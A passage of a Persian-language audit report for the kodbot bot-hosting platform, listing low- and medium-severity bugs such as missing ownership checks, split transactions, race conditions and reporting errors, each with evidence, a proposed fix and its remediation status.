- **توضیح مشکل:** pip با sys.executable و --break-system-packages در همان محیط پایتونی که خود کدبات از آن import می‌کند و برای همه‌ی ربات‌ها اجرا می‌شود. نصب یک پکیج توسط یک کاربر می‌تواند وابستگی‌های خود میزبان (requests و ...) یا کتابخانه‌ی ربات کاربر دیگر را ارتقا/تنزل/بازنویسی کند. علاوه بر این، نصب خودکار کتابخانه‌ای که از قبل جزو وابستگی‌های میزبان است (مثل requests) با returncode=0 به نام کاربر در library_installs ثبت می‌شود و اگر ادمین آن را از پنل حذف کند (handle_admin_library_delete) `pip uninstall -y requests` روی خود میزبان اجرا می‌شود.
- **شرایط وقوع:** نصب پکیجی با وابستگی pin‌شده‌ی ناسازگار، یا حذف ردیف کتابخانه‌ی خودکار توسط ادمین.
- **تأثیر احتمالی:** شکستن پروسه‌ی اصلی کدبات در ری‌استارت بعدی یا ربات‌های کاربران دیگر (قطعی سرویس)، تداخل نسخه‌ها بین کاربران.
- **دلیل قرار گرفتن در سطح متوسط:** اثر بالقوه قطعی سرویس دارد ولی بدون مهاجم به شرایط خاص نیاز دارد و رفع کامل نیازمند تغییر معماری است → متوسط (مسیر عمدی با URL در G2-01 پوشش داده شده).
- **راهکار اصلاح:** کمینه: (۱) کتابخانه‌هایی که پیش از نصب در محیط میزبان وجود دارند (importlib.metadata) به نام کاربر ثبت نشوند یا با پرچم جدا ثبت شوند و pip uninstall برای آن‌ها انجام نشود؛ (۲) pip با `--upgrade-strategy only-if-needed` (پیش‌فرض) و constraints فایل وابستگی‌های میزبان (`-c` از نسخه‌های فعلی) اجرا شود تا وابستگی‌های میزبان تنزل/ارتقا نیابند. بلندمدت: نصب در venv یا `--target` جدا به ازای هر کاربر/ربات و افزودن آن به PYTHONPATH در build_bot_env.
- **شواهد:** L90 `[sys.executable, "-m", "pip", "install", lib, ..., "--break-system-packages", ...]`؛ handlers/admin/libraries.py L69 `subprocess.run([sys.executable, "-m", "pip", "uninstall", "-y", row["library_name"], "--break-system-packages"], ...)`؛ آزمون پویای G2-02 نشان داد `requests` (وابستگی میزبان) با import ساده به نام کاربر به وضعیت installed ثبت می‌شود.
- **وضعیت اصلاح:** 🟡 رفع جزئی (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

## ۴. مشکلات عادی (Low)

| شناسه | عنوان | فایل اصلی | دسته |
|---|---|---|---|
| L-01 | share_to_group بدون بررسی مالکیت پروژه و گروه رکورد اشتراک درج می‌کند | `kodbot/handlers/routes/web.py` | امنیتی |
| L-02 | ثبت درخواست استقرار در دو تراکنش جدا؛ ربات pending بدون درخواست در صورت خطا | `kodbot/handlers/hosting/deploy.py` | دیتابیس |
| L-03 | snapshot دیتابیس در حالت قفل بی‌صدا به کپی خام (احتمالاً ناسازگار) برمی‌گردد | `kodbot/services/hosting/db_files.py` | دیتابیس |
| L-04 | حذف ربات pending درخواست deploy آن را لغو نمی‌کند؛ تأیید بعدی ادمین کرش می‌کند و درخواست approved ثبت می‌شود | `kodbot/services/hosting/lifecycle.py` | دیتابیس |
| L-05 | check_plan_limit غیراتمی است (TOCTOU) و درخواست‌های هم‌زمان می‌توانند از سقف پلن عبور کنند | `kodbot/access/plans.py` | همزمانی |
| L-06 | check_activation برای کاربر فعالی که چک کانال را رد کند (یا هنگام خطای API بله) «نیاز به دعوت» برمی‌گرداند و دو بار getChatMember می‌زند | `kodbot/access/membership.py` | منطقی |
| L-07 | جریان اخبار/درباره ما رسانه را نادیده می‌گیرد و ورودی خالی، محتوا را پاک یا خبر خالی را همگانی می‌کند | `kodbot/handlers/admin/content.py` | منطقی |
| L-08 | «درآمد این ماه» ساعت فعلی روز را نگه می‌دارد و پرداخت‌های اول ماه قبل از آن ساعت را حساب نمی‌کند | `kodbot/handlers/admin/finance.py` | منطقی |
| L-09 | لیست درخواست‌ها و تیکت‌ها جدیدترین‌ها را با سقف ثابت نشان می‌دهد و صفحه‌بندی ندارد؛ موارد قدیمی پنهان می‌مانند و شمارش گمراه‌کننده است | `kodbot/handlers/admin/requests.py` | منطقی |
| L-10 | قواعد اعلام‌شده‌ی خرید اشتراک (محدودیت ۳ بار خرید پایه و max_buy) هیچ‌جا اعمال نمی‌شوند | `kodbot/handlers/commerce/subscription.py` | منطقی |
| L-11 | مدت 'yearly' در نگاشت نام فارسی نیست؛ متن منو و توضیح فاکتور «yearly» خام نمایش داده می‌شود | `kodbot/handlers/commerce/subscription.py` | منطقی |
| L-12 | پس از ترکیب موفق، state پاک می‌شود ولی پیام از کاربر می‌خواهد «دو ایموجی دیگر بفرست» | `kodbot/handlers/fun.py` | منطقی |
| L-13 | اعتبارسنجی zip آپدیت با شناسه‌ی مدیر به‌جای صاحب ربات و از دست رفتن owner_id/admin_direct پس از انقضای staging | `kodbot/handlers/hosting/upload.py` | منطقی |
| L-14 | /help دستورات /stats، /invite و /support را معرفی می‌کند که هیچ‌جا پیاده‌سازی نشده‌اند | `kodbot/handlers/router.py` | منطقی |
| L-15 | پاسخ ادمین به تیکت ناموجود: state با user_id=0 ساخته می‌شود و به ادمین «پاسخ ارسال شد» گفته می‌شود | `kodbot/handlers/routes/admin.py` | منطقی |
| L-16 | پیش‌نمایش پروژه فایل را ارسال نمی‌کند ولی پیام «ارسال شد» می‌دهد و فایل در LOGS_DIR باقی می‌ماند | `kodbot/handlers/web/projects.py` | منطقی |
| L-17 | دانلود ZIP/HTML از fallback ستون‌های اصلی (html_code/css_code/js_code و project_name) استفاده نمی‌کند — ناسازگار با پیش‌نمایش | `kodbot/handlers/web/projects.py` | منطقی |
| L-18 | send_broadcast برخلاف _broadcast_to_all_users به کاربران مسدود هم پیام می‌فرستد | `kodbot/services/broadcast.py` | منطقی |
| L-19 | استخراج ایموجی دنباله‌های ZWJ و keycap را اشتباه تجزیه می‌کند | `kodbot/services/emoji.py` | منطقی |
| L-20 | هرس بکاپ بدون توجه به نوع؛ بکاپ‌های دیتابیس آخرین بکاپ کد را حذف می‌کنند و بازیابی فایل‌های گم‌شده در «استقرار دوباره» از کار می‌افتد | `kodbot/services/hosting/backups.py` | منطقی |
| L-21 | «ریست دیتابیس» برخی جدول‌های کاربر را خالی نمی‌کند ولی موفق گزارش می‌دهد | `kodbot/services/hosting/databases.py` | منطقی |
| L-22 | ترتیب نادرست unescape در مقدار دوکوتیشنی .env | `kodbot/services/hosting/env_vars.py` | منطقی |
| L-23 | لاگ ربات در هر (ری)استارت با حالت 'w' بازنویسی می‌شود؛ traceback علت کرش از بین می‌رود | `kodbot/services/hosting/process.py` | منطقی |
| L-24 | مانیتور منابع با pid کهنه داده‌ی پروسه‌ی دیگر را «فعال» نشان می‌دهد و CPU همیشه 0 است | `kodbot/services/hosting/process.py` | منطقی |
| L-25 | فایل‌های ZIP بازبینی scraper برای درخواست‌های ردشده/بی‌پاسخ هرگز حذف نمی‌شوند و رد کردن وضعیت را بررسی نمی‌کند | `kodbot/handlers/web/tools.py` | پایداری |
| L-26 | فایل‌های render_*.html لاگ ادمین هرگز حذف نمی‌شوند | `kodbot/services/hosting/logs.py` | پایداری |
| L-27 | نبود چرخش لاگ؛ رسیدن لاگ به RLIMIT_FSIZE=200MB باعث خطای نوشتن در خود ربات می‌شود | `kodbot/services/hosting/process.py` | پایداری |
| L-28 | توقف ربات فقط پروسه‌ی اصلی را می‌کشد، نه زیرپروسه‌های آن | `kodbot/services/hosting/process.py` | پایداری |
| L-29 | فهرست دیتابیس‌ها سقف ندارد و برای هر فایل به‌صورت همگام اتصال SQLite باز می‌کند | `kodbot/services/hosting/databases.py` | عملکرد |
| L-30 | خواندن کامل فایل لاگ (تا ۲۰۰MB) در حافظه برای نمایش چند خط آخر | `kodbot/services/hosting/logs.py` | عملکرد |
| L-31 | حلقه‌ی اصلی پاسخ ok:false از getUpdates (401/409) را بی‌صدا نادیده می‌گیرد و نبود BOT_TOKEN بررسی نمی‌شود | `kodbot/app.py` | مدیریت خطا |
| L-32 | _send_md_safe در هر خطا (حتی timeout شبکه) دوباره ارسال می‌کند و _edit_md_safe نتیجه‌ی تلاش اول را برمی‌گرداند | `kodbot/bale/messaging.py` | مدیریت خطا |
| L-33 | خطاهای غیر DeployError هنگام استخراج zip دیتابیس بدون پیام به کاربر | `kodbot/handlers/hosting/database.py` | مدیریت خطا |
| L-34 | تأیید استقرار رباتی که صاحبش حذف کرده یا شکست راه‌اندازی: استثنا یا پیام موفقیت نادرست | `kodbot/handlers/hosting/deploy.py` | مدیریت خطا |
| L-35 | callback_data ناقص/نامعتبر استثنا می‌دهد (ValueError/IndexError/KeyError) و کاربر بی‌پاسخ می‌ماند | `kodbot/handlers/router.py` | مدیریت خطا |
| L-36 | project_id کهنه در state پس از حذف پروژه باعث TypeError در پیش‌نمایش/دانلود می‌شود؛ حذف، رکوردهای وابسته را باقی می‌گذارد | `kodbot/handlers/web/projects.py` | مدیریت خطا |
| L-37 | دسترسی مستقیم به PLANS[plan] و u['plan'] بدون بررسی None/کلید نامعتبر | `kodbot/handlers/web/projects.py` | مدیریت خطا |
| L-38 | شکست پس از Popen موفق، پروسه را در حال اجرا رها می‌کند ولی None برمی‌گرداند | `kodbot/services/hosting/process.py` | مدیریت خطا |
| L-39 | استثنای پیش‌بینی‌نشده در _do_lib_install درخواست را برای همیشه pending می‌گذارد و کاربر/مدیر مطلع نمی‌شوند | `kodbot/services/libraries.py` | مدیریت خطا |
| L-40 | پیام همگانی با نوع پیام پشتیبانی‌نشده (مکان، مخاطب و …) متن خالی همگانی می‌کند و پیش از ارسال واقعی «ارسال‌شده» ثبت می‌شود | `kodbot/handlers/admin/communication.py` | اعتبارسنجی |
| L-41 | جستجوی کاربر با پیام بدون متن، یک کاربر تصادفی بدون یوزرنیم را نشان می‌دهد؛ اگر کاربر پیدا نشود، مدیر در state جستجو گیر می‌کند | `kodbot/handlers/admin/users.py` | اعتبارسنجی |
| L-42 | جریان‌هایی که به همه‌ی مدیران پیام می‌دهند (تیکت، بازو استور) بدون سقف/ضدتکرار هستند؛ max_support_tickets اعمال نمی‌شود | `kodbot/handlers/community/tickets.py` | اعتبارسنجی |
| L-43 | callback دست‌ساز bot_db_pick:<id>:a در جریان جایگزینی باعث TypeError می‌شود؛ اندیس منفی پذیرفته می‌شود | `kodbot/handlers/hosting/database.py` | اعتبارسنجی |
| L-44 | اعتبارسنجی ناقص ورودی‌های عددی ادمین (isdigit با ارقام یونیکد، نبود سقف درصد/ساعت/امتیاز) | `kodbot/handlers/routes/admin.py` | اعتبارسنجی |
| L-45 | در stateهای ورود کد خام، پیام غیرمتنی (عکس/استیکر/فایل) کل HTML/CSS/JS پروژه را با رشته‌ی خالی جایگزین می‌کند | `kodbot/handlers/routes/web.py` | اعتبارسنجی |
| L-46 | مقدار متغیر محیطی حاوی بایت null پذیرفته می‌شود و اجرای ربات را دائماً شکست می‌دهد | `kodbot/services/hosting/env_vars.py` | اعتبارسنجی |
| L-47 | پارس requirements.txt نسخه‌ها و extras را دور می‌ریزد و `~=` و کامنت انتهای خط را خراب می‌کند | `kodbot/services/hosting/requirements.py` | اعتبارسنجی |
| L-48 | sanitize_filename با بریدن به ۱۰۰ کاراکتر پسوند فایل را حذف می‌کند | `kodbot/utils/files.py` | اعتبارسنجی |

### L-01 — share_to_group بدون بررسی مالکیت پروژه و گروه رکورد اشتراک درج می‌کند

- **دسته:** امنیتی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G4_routes-15, G6-17
- **فایل و محل دقیق:**
  - `kodbot/handlers/routes/web.py` — route_callback شاخه share_to_group (L113-L123)
  - `kodbot/handlers/web/projects.py` — handle_web_share_project (L459-L481)؛ handlers/routes/web.py share_to_group (L113-L124)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/web/projects.py`
- **توضیح مشکل:** project_id و group_id از callback_data بدون بررسی اینکه پروژه متعلق به فرستنده و گروه متعلق به او باشد، در web_project_shares درج می‌شوند (FK در SQLite بدون PRAGMA foreign_keys اعمال نمی‌شود). رکورد تکراری هم جلوگیری نمی‌شود. فعلاً جدول web_project_shares هیچ‌جا خوانده نمی‌شود، پس اثر فعلی فقط آلودگی داده است، اما هر قابلیت آینده‌ای که از این جدول دسترسی بدهد بلافاصله آسیب‌پذیر خواهد بود.
  - _جنبهی تکمیلی (G6-17):_ project_id از callback_data در handle_web_share_project و share_to_group با مالکیت کاربر بررسی نمی‌شود و group_id هم با owner_id تطبیق داده نمی‌شود؛ هر کاربر می‌تواند برای هر پروژه/گروهی ردیف web_project_shares بسازد. در حال حاضر هیچ کدی web_project_shares را نمی‌خواند، پس اثر فعلی فقط ردیف‌های بی‌اعتبار است، اما هر خواننده‌ی آینده‌ی این جدول بلافاصله به نشت پروژه تبدیل می‌شود.
- **شرایط وقوع:** callback دست‌ساز share_to_group:<any_project>:<any_group>.
- **تأثیر احتمالی:** درج رکوردهای دلخواه/تکراری و رشد بی‌رویه‌ی جدول؛ آسیب‌پذیری نهفته‌ی دسترسی برای آینده.
- **دلیل قرار گرفتن در سطح عادی:** نبود بررسی مالکیت در عملیات نوشتنی، ولی بدون مصرف‌کننده‌ی فعلی؛ «عادی».
- **راهکار اصلاح:** پیش از INSERT بررسی SELECT 1 FROM web_projects WHERE id=? AND user_id=? و SELECT 1 FROM web_groups WHERE id=? AND owner_id=?؛ جلوگیری از تکرار با INSERT OR IGNORE و قید UNIQUE(project_id, group_id) در مهاجرت بخش DB (اختیاری).
- **شواهد:** web.py L113-L123: parts = data.split(":"); project_id = int(parts[1]); group_id = int(parts[2]); conn.execute("INSERT INTO web_project_shares (project_id, group_id, permission) VALUES (?, ?, ?)", (project_id, group_id, "view")). ripgrep web_project_shares: فقط schema.py L118 و همین INSERT. db/connection.get_db هیچ PRAGMA foreign_keys ندارد.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-02 — ثبت درخواست استقرار در دو تراکنش جدا؛ ربات pending بدون درخواست در صورت خطا

- **دسته:** دیتابیس | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G3-14
- **فایل و محل دقیق:**
  - `kodbot/handlers/hosting/deploy.py` — handle_deploy_submit (L164-L180)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/hosting/update.py`
- **توضیح مشکل:** ابتدا INSERT deployed_bots و commit، سپس INSERT pending_requests و commit دوم انجام می‌شود؛ خطا بین آن دو (مثلاً database is locked) رباتی pending بدون درخواست باقی می‌گذارد که در فهرست مدیران دیده نمی‌شود، پوشه‌اش ماندگار است و نام را برای کاربر اشغال می‌کند؛ پروژه هم از staging منتقل شده و state معتبر نیست. مشابه آن در update.py handle_bot_update_submit پس از انتقال به pending_dir، خطای INSERT پوشه را بی‌صاحب رها می‌کند.
- **شرایط وقوع:** خطای SQLite یا قفل طولانی بین دو commit.
- **تأثیر احتمالی:** ردیف یتیم و پوشه‌ی ماندگار؛ نام ربات قفل می‌شود.
- **دلیل قرار گرفتن در سطح عادی:** نوشتن ناقص محدود و نادر؛ عادی.
- **راهکار اصلاح:** هر دو INSERT در یک تراکنش با یک commit؛ در صورت خطا rollback و حذف امن پوشه‌ی نهایی (final_dir) و پاسخ خطا به کاربر؛ در update.py نیز در صورت خطای INSERT پوشه‌ی pending_dir پاک شود.
- **شواهد:** deploy.py L164-L170 (INSERT و commit اول) و L172-L180 (INSERT و commit دوم)؛ update.py L158-L167.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-03 — snapshot دیتابیس در حالت قفل بی‌صدا به کپی خام (احتمالاً ناسازگار) برمی‌گردد

- **دسته:** دیتابیس | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G2-14
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/db_files.py` — _sqlite_snapshot (L80-L105) و _snapshot_or_copy (L108-L115)
- **فایلهای مرتبط دیگر:** `kodbot/services/hosting/databases.py`, `kodbot/services/hosting/updates.py`
- **توضیح مشکل:** _snapshot_or_copy هر sqlite3.Error را «فایل SQLite نیست» فرض می‌کند و shutil.copy2 انجام می‌دهد. اما وقتی ربات در حال نوشتن است (journal حالت rollback با قفل EXCLUSIVE) خطای OperationalError 'database is locked' هم sqlite3.Error است؛ در این حالت کپی خام فایلی در میانه‌ی نوشتن گرفته می‌شود. db_export_service (L111) عمداً ربات را در حال اجرا نگه می‌دارد و apply_bot_update بکاپ را قبل از توقف می‌گیرد (updates.py L87 قبل از L94).
- **شرایط وقوع:** خروجی گرفتن/بکاپ از دیتابیس ربات در حال اجرا که هم‌زمان تراکنش نوشتنی طولانی دارد.
- **تأثیر احتمالی:** فایل خروجی یا بکاپ ممکن است خراب/ناسازگار باشد در حالی که فقط یک warning لاگ می‌شود.
- **دلیل قرار گرفتن در سطح عادی:** داده‌ی اصلی آسیب نمی‌بیند ولی نسخه‌ی بکاپ/خروجی می‌تواند ناسالم باشد؛ شرایط خاص → عادی.
- **راهکار اصلاح:** fallback فقط زمانی که هدر فایل 'SQLite format 3\0' نیست (یا خطا DatabaseError 'not a database' است) انجام شود؛ برای OperationalError قفل، چند بار با تأخیر retry و در نهایت خطا بالا رود تا فراخواننده پیام «ربات مشغول است» بدهد.
- **شواهد:** L111-L115 `except sqlite3.Error as e: ... shutil.copy2(src, dst)`؛ sqlite3.OperationalError زیرکلاس sqlite3.Error است؛ databases.py L111 `with bot_op_lock(bot_id):  # ربات در حال اجرا می‌ماند`.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-04 — حذف ربات pending درخواست deploy آن را لغو نمی‌کند؛ تأیید بعدی ادمین کرش می‌کند و درخواست approved ثبت می‌شود

- **دسته:** دیتابیس | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G1-11
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/lifecycle.py` — delete_bot_service (L184, L191-L195)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/hosting/deploy.py`, `kodbot/services/hosting/updates.py`
- **توضیح مشکل:** delete_bot_service فقط cancel_pending_updates_for_bot (نوع deploy_update) را صدا می‌زند؛ ردیف pending_requests از نوع 'deploy' برای همان bot_id باقی می‌ماند و پیام ادمین با دکمه‌ی تأیید معتبر است. کاربر می‌تواند ربات pending را حذف کند (need_manageable=False). تأیید ادمین پس از آن ابتدا درخواست را approved می‌کند و سپس روی bot=None با TypeError متوقف می‌شود و پاسخی به ادمین داده نمی‌شود.
- **شرایط وقوع:** کاربر ربات در انتظار تأیید را حذف کند و ادمین بعداً روی «✅ تایید» بزند.
- **تأثیر احتمالی:** داده‌ی ناسازگار در pending_requests، خطای بدون پاسخ برای ادمین.
- **دلیل قرار گرفتن در سطح عادی:** خطای محدود در حالت نامعمول = عادی.
- **راهکار اصلاح:** در delete_bot_service درخواست‌های pending از نوع 'deploy' همان bot_id هم cancelled شوند (توسعه‌ی cancel_pending_updates_for_bot برای هر دو نوع)؛ در handle_admin_approve_deploy نبود ردیف ربات بررسی و پاسخ داده شود.
- **شواهد:** هارنس: ربات pending + pending_requests(type='deploy') → delete_bot_service(1, owner_id=500) ok → درخواست هنوز {'type': 'deploy', 'status': 'pending'}؛ سپس handle_admin_approve_deploy → TypeError: 'NoneType' object is not subscriptable و وضعیت درخواست 'approved'.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-05 — check_plan_limit غیراتمی است (TOCTOU) و درخواست‌های هم‌زمان می‌توانند از سقف پلن عبور کنند

- **دسته:** همزمانی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G7-17
- **فایل و محل دقیق:**
  - `kodbot/access/plans.py` — check_plan_limit (L10-L43)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/libraries.py`, `kodbot/services/hosting/lifecycle.py`, `kodbot/services/hosting/requirements.py`, `kodbot/services/hosting/updates.py`
- **توضیح مشکل:** شمارش رکوردهای running/installed و تصمیم جدا از عمل start/install انجام می‌شود؛ قفل bot_operation فقط per-bot است، پس ری‌استارت/استقرار دوباره‌ی هم‌زمان دو ربات متوقف (یا دو نصب کتابخانه) هر دو از بررسی رد می‌شوند.
- **شرایط وقوع:** کاربر در سقف-۱ دو عملیات start/redeploy روی دو ربات متفاوت یا دو نصب کتابخانه را هم‌زمان بفرستد (۱۶ worker موازی).
- **تأثیر احتمالی:** عبور محدود از سقف ربات/کتابخانه‌ی پلن.
- **دلیل قرار گرفتن در سطح عادی:** race محدود با اثر کوچک.
- **راهکار اصلاح:** یک قفل per-user برای منابع پلن (مثلاً dict از threading.Lock در access/plans) که بررسی سقف و تغییر وضعیت به running/installed را در یک بخش بحرانی نگه دارد؛ یا UPDATE شرطی در یک تراکنش BEGIN IMMEDIATE در سرویس‌ها.
- **شواهد:** کد: L21-L28 شمارش در یک اتصال و بازگشت؛ lifecycle.py L57 `with bot_operation(bot_id)` قفل per-bot و L63-L74 check سپس start/_set_bot_fields(status='running').
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-06 — check_activation برای کاربر فعالی که چک کانال را رد کند (یا هنگام خطای API بله) «نیاز به دعوت» برمی‌گرداند و دو بار getChatMember می‌زند

- **دسته:** منطقی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G7-18
- **فایل و محل دقیق:**
  - `kodbot/access/membership.py` — check_activation (L61-L76)، verify_required_channels (L38-L58)
- **توضیح مشکل:** برای کاربر is_active=1 که verify شکست بخورد، کد به شاخه‌ی دعوت می‌افتد؛ اگر invite_count کمتر از REQUIRED_INVITES باشد (مثلاً کاربری که مدیر فعال کرده یا بعد از افزایش سقف دعوت) پیام need_invites می‌گیرد نه need_channel. verify دوباره هم صدا زده می‌شود (دو دور شبکه). خطای API بله هم «عضو نیست» حساب می‌شود.
- **شرایط وقوع:** کاربر فعال کانال را ترک کند یا API بله موقتاً خطا دهد.
- **تأثیر احتمالی:** پیام گمراه‌کننده و درخواست دعوت از کاربر فعال؛ فراخوانی شبکه‌ی اضافه.
- **دلیل قرار گرفتن در سطح عادی:** ناسازگاری رفتاری در حالت خاص.
- **راهکار اصلاح:** برای کاربر فعال، شکست کانال مستقیماً need_channel برگرداند؛ نتیجه‌ی verify یک بار محاسبه و استفاده شود؛ خطای API (ok=False) از «عضو نیست» تفکیک و حداقل لاگ شود.
- **شواهد:** کد L65-L72: `if u["is_active"] and not u["is_blocked"]: if verify_required_channels(...)` سپس `invite_needed = ...` و دوباره `if not verify_required_channels(user_id)`؛ L45-L48: پاسخ {'ok': False} → result={} → status None → not member.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-07 — جریان اخبار/درباره ما رسانه را نادیده می‌گیرد و ورودی خالی، محتوا را پاک یا خبر خالی را همگانی می‌کند

- **دسته:** منطقی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G5-11
- **فایل و محل دقیق:**
  - `kodbot/handlers/admin/content.py` — handle_admin_news_input (L43-L77)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/routes/admin.py`
- **توضیح مشکل:** پیام راهنمای admin_broadcast_news در routes/admin.py (L371) می‌گوید «متن یا رسانه را ارسال کنید»، ولی handle_admin_news_input فقط text/caption را برمی‌دارد و رسانه را دور می‌ریزد. برای عکس بدون کپشن یا استیکر، text='' است و: در admin_edit_news و admin_edit_about محتوای فعلی با رشته‌ی خالی بازنویسی می‌شود، و در admin_broadcast_news پیام «📰 خبر جدید» بدون متن برای همه ارسال می‌شود. فقط شاخه‌ی help_guide ورودی خالی را رد می‌کند.
- **شرایط وقوع:** مدیر در این stateها رسانه‌ی بدون کپشن یا پیام بدون متن می‌فرستد.
- **تأثیر احتمالی:** پاک شدن ناخواسته‌ی اخبار یا درباره ما و ارسال همگانی پیام خالی به همه‌ی کاربران.
- **دلیل قرار گرفتن در سطح عادی:** خطای محدود روی ورودی غیرعادی بدون اثر امنیتی → عادی.
- **راهکار اصلاح:** مثل شاخه‌ی help_guide، برای هر سه state اگر text.strip() خالی بود پیام خطا بدهید و state را نگه دارید. اگر خبر همگانی با رسانه هم لازم است، همان استخراج media در communication.handle_broadcast_content را در یک تابع کمکی مشترک بگذارید و این‌جا هم استفاده کنید. در غیر این صورت متن راهنما را به «متن خبر» اصلاح کنید.
- **شواهد:** کد: L46 `text = message.get('text') or message.get('caption') or ''`؛ L51 `set_setting('news_content', text)` و L65 `_broadcast_to_all_users(f'📰 *خبر جدید*\n\n{text}', ...)` بدون بررسی خالی بودن. فقط L79 برای help_guide `if text.strip():` دارد.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-08 — «درآمد این ماه» ساعت فعلی روز را نگه می‌دارد و پرداخت‌های اول ماه قبل از آن ساعت را حساب نمی‌کند

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G5-09
- **فایل و محل دقیق:**
  - `kodbot/handlers/admin/finance.py` — handle_revenue_panel (L102)
- **توضیح مشکل:** `datetime.now().replace(day=1).isoformat()` فقط روز را ۱ می‌کند و ساعت/دقیقه/ثانیه‌ی فعلی را نگه می‌دارد. پس هر پرداختی در روز اول ماه که پیش از ساعت فعلی باشد از «درآمد این ماه» حذف می‌شود.
- **شرایط وقوع:** هر بار که پنل درآمد باز می‌شود و در روز اول ماه پرداختی وجود دارد.
- **تأثیر احتمالی:** گزارش مالی ماهانه کمتر از واقعیت نشان داده می‌شود.
- **دلیل قرار گرفتن در سطح عادی:** خطای محاسبه‌ی محدود در گزارش، بدون اثر روی داده → عادی.
- **راهکار اصلاح:** `datetime.now().replace(day=1, hour=0, minute=0, second=0, microsecond=0)`.
- **شواهد:** Harness (امروز 2026-11-26 ساعت ~02:00): پرداخت 1000 با created_at='2026-11-01T00:00:01' → پنل: «کل درآمد: 1,000» ولی «درآمد این ماه: 0».
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-09 — لیست درخواست‌ها و تیکت‌ها جدیدترین‌ها را با سقف ثابت نشان می‌دهد و صفحه‌بندی ندارد؛ موارد قدیمی پنهان می‌مانند و شمارش گمراه‌کننده است

- **دسته:** منطقی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G5-14
- **فایل و محل دقیق:**
  - `kodbot/handlers/admin/requests.py` — handle_pending_requests (L22-L43)؛ tickets.handle_tickets_admin (L19-L30)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/admin/tickets.py`, `kodbot/handlers/routes/admin.py`
- **توضیح مشکل:** درخواست‌ها با `ORDER BY created_at DESC LIMIT 20` و تیکت‌ها با `DESC LIMIT 15` خوانده می‌شوند و عنوان از len(rows) استفاده می‌کند. وقتی بیش از ۲۰ درخواست یا ۱۵ تیکت باز وجود دارد، قدیمی‌ترین‌ها (که بیشتر از همه منتظرند) از پنل دیده نمی‌شوند و عدد عنوان حداکثر ۲۰ یا ۱۵ است.
- **شرایط وقوع:** صف درخواست یا تیکت بزرگ‌تر از سقف.
- **تأثیر احتمالی:** قدیمی‌ترین درخواست‌ها و تیکت‌ها نادیده می‌مانند و مدیر از حجم واقعی صف خبر ندارد.
- **دلیل قرار گرفتن در سطح عادی:** ناسازگاری رفتاری در حالت خاص، بدون از دست رفتن داده → عادی.
- **راهکار اصلاح:** COUNT(*) واقعی را جدا نشان دهید و صفحه‌بندی (مثل view_users_list:<page>) با ترتیب ASC (قدیمی‌ترین اول) اضافه کنید. prefixهای جدید باید در routes/admin.py ثبت شوند.
- **شواهد:** کد: requests.py L24 و L41، tickets.py L21 و L30.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-10 — قواعد اعلام‌شده‌ی خرید اشتراک (محدودیت ۳ بار خرید پایه و max_buy) هیچ‌جا اعمال نمی‌شوند

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G6-14, G8-21
- **فایل و محل دقیق:**
  - `kodbot/handlers/commerce/subscription.py` — handle_checkout (L72-L108)، handle_pay_now (L111-L172)؛ services/payments.py _activate_subscription L53-L64
  - `kodbot/services/discounts.py` — validate_discount_code (L40-L45) + services/payments._activate_subscription (L53-L64)
- **فایلهای مرتبط دیگر:** `kodbot/services/discounts.py`, `kodbot/services/payments.py`
- **توضیح مشکل:** پس از سومین خرید پایه به کاربر گفته می‌شود «از این به بعد برای خرید اشتراک پایه، ابتدا باید یک بار اشتراک حرفه‌ای تهیه کنید» و PLANS برای هر مدت max_buy دارد، اما handle_checkout/handle_pay_now هیچ‌کدام basic_buy_count یا max_buy را بررسی نمی‌کنند؛ basic_buy_count هم هرگز با خرید حرفه‌ای ریست نمی‌شود.
  - _جنبهی تکمیلی (G8-21):_ max_discount_codes فقط برای مقدار 0 بررسی می‌شود (کامنت «بررسی حداکثر کد همزمان» نادرست است)؛ max_buy هر اشتراک هیچ‌جا بررسی نمی‌شود؛ پس از سومین خرید basic به کاربر گفته می‌شود از این به بعد باید ابتدا حرفه‌ای بخرد اما checkout چنین بررسی‌ای ندارد.
- **شرایط وقوع:** کاربر بیش از ۳ بار پلن پایه یا بیش از max_buy یک مدت را می‌خرد.
- **تأثیر احتمالی:** ناسازگاری بین پیام به کاربر و رفتار واقعی؛ قاعده‌ی قیمت‌گذاری عملاً بی‌اثر.
- **دلیل قرار گرفتن در سطح عادی:** ناسازگاری منطقی کم‌اثر؛ عادی. اعمال یا حذف قاعده تصمیم محصول است.
